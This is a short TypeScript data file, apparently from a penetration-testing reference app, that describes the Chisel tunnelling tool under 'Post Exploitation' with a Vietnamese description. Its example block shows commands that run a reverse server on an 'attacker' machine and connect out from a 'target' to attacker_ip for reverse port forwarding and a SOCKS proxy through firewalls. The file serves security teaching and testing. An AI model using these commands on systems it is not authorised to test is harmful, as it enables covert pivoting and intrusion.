import type { KaliTool } from "../vulnerabilities";

export const chiselTool: KaliTool = {
  name: "Chisel",
  category: "Post Exploitation",
  description:
    "HTTP tunnel nhanh, dùng để tạo port forwarding/tunneling qua firewalls.",
  usage: "chisel [server|client] [options]",
  flags: [
    { flag: "server", desc: "Run as server" },
    { flag: "client", desc: "Run as client" },
    { flag: "-p", desc: "Port to listen on" },
    { flag: "--reverse", desc: "Allow reverse port forwarding" },
    { flag: "-v", desc: "Verbose mode" },
  ],
  example: `# Trên attacker (server):
chisel server -p 8000 --reverse

# Trên target (client) - reverse port forward:
chisel client attacker_ip:8000 R:9999:127.0.0.1:80

# SOCKS proxy:
# Server: chisel server -p 8000 --reverse
# Client: chisel client attacker_ip:8000 R:socks`,
};
